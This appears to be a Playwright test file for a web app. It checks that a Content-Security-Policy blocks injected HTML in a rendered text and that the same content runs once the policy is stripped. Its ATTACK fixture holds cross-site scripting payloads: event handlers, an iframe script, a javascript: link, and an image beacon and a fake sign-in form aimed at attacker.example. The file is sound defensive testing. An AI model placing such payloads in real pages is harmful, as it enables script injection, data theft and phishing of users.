import { type Page, expect } from "@playwright/test";
import type { Content } from "../src/api/client";
import { HEADERS, generatedText, json } from "./page";
import { type Server, test } from "./server";

/** What a hole in the rendering of a text could let through. */
const ATTACK = `
  <h1>A text</h1>
  <img src="data:," onerror="window.attacked = true">
  <svg onload="window.attacked = true"></svg>
  <iframe srcdoc="<script>parent.attacked = true</script>"></iframe>
  <style>h1 { color: rgb(1, 2, 3) }</style>
  <img src="https://attacker.example/?stolen">
  <a href="javascript:window.attacked = true">Read more</a>
  <form action="https://attacker.example/"><button>Sign in again</button></form>`;

/** An older version of a text: the app shows it as the server rendered it, and not in a form. */
async function oldText(page: Page, server: Server): Promise<string> {
  const path = await generatedText(page, server);
  const text = `${server.url}/api/v2${path}`;
  const old = await json<Content>(page.request.get(text, { headers: HEADERS }));
  const data = { base_version: 1, data: { ...old.data, tagline: "Changed since" } };
  await page.request.post(`${text}/versions`, { headers: HEADERS, data });
  await page.request.post(`${server.url}/api/v2/session`, { headers: HEADERS });
  return `${path}?version=1`;
}

/** Opens the text with the attack in it, and returns the addresses that got a request. */
async function open(page: Page, address: string, policy: boolean): Promise<string[]> {
  const asked: string[] = [];
  await page.route("https://attacker.example/**", async (route) => {
    asked.push(route.request().url());
    await route.abort();
  });
  await page.route(`**/api/v2${address}`, async (route) => {
    const response = await route.fetch();
    const content = (await response.json()) as Content;
    await route.fulfill({ response, json: { ...content, html: ATTACK } });
  });
  if (!policy) {
    await page.route((url) => url.pathname + url.search === address, async (route) => {
      const response = await route.fetch();
      const headers = Object.entries(response.headers());
      const others = headers.filter(([name]) => name !== "content-security-policy");
      await route.fulfill({ response, headers: Object.fromEntries(others) });
    });
  }
  await page.goto(address);
  await expect(page.getByRole("heading", { name: "A text" })).toBeVisible();
  return asked;
}

const attacked = (page: Page) => page.evaluate(() => "attacked" in window);
const color = (page: Page) =>
  page.getByRole("heading", { name: "A text" }).evaluate((e) => getComputedStyle(e).color);

test("a script in a text does not run, even if the server let it through", async ({
  page,
  server,
  blocked,
}) => {
  const asked = await open(page, await oldText(page, server), true);
  await page.getByRole("link", { name: "Read more" }).click();
  // One each for the two handlers, the frame, the style, the picture and the link.
  await expect.poll(() => blocked.length).toBe(6);
  expect(await attacked(page)).toBe(false);
  expect(await color(page)).not.toBe("rgb(1, 2, 3)");
  // Not click(): it would wait for the page that the form asks for.
  await page.getByRole("button", { name: "Sign in again" }).dispatchEvent("click");
  await expect.poll(() => blocked.length).toBe(7);
  blocked.length = 0;
  expect(asked).toEqual([]);
});

test("without the policy the same text would run its script", async ({ page, server }) => {
  const asked = await open(page, await oldText(page, server), false);
  await expect.poll(() => attacked(page)).toBe(true);
  await expect.poll(() => asked).toEqual(["https://attacker.example/?stolen"]);
  expect(await color(page)).toBe("rgb(1, 2, 3)");
});
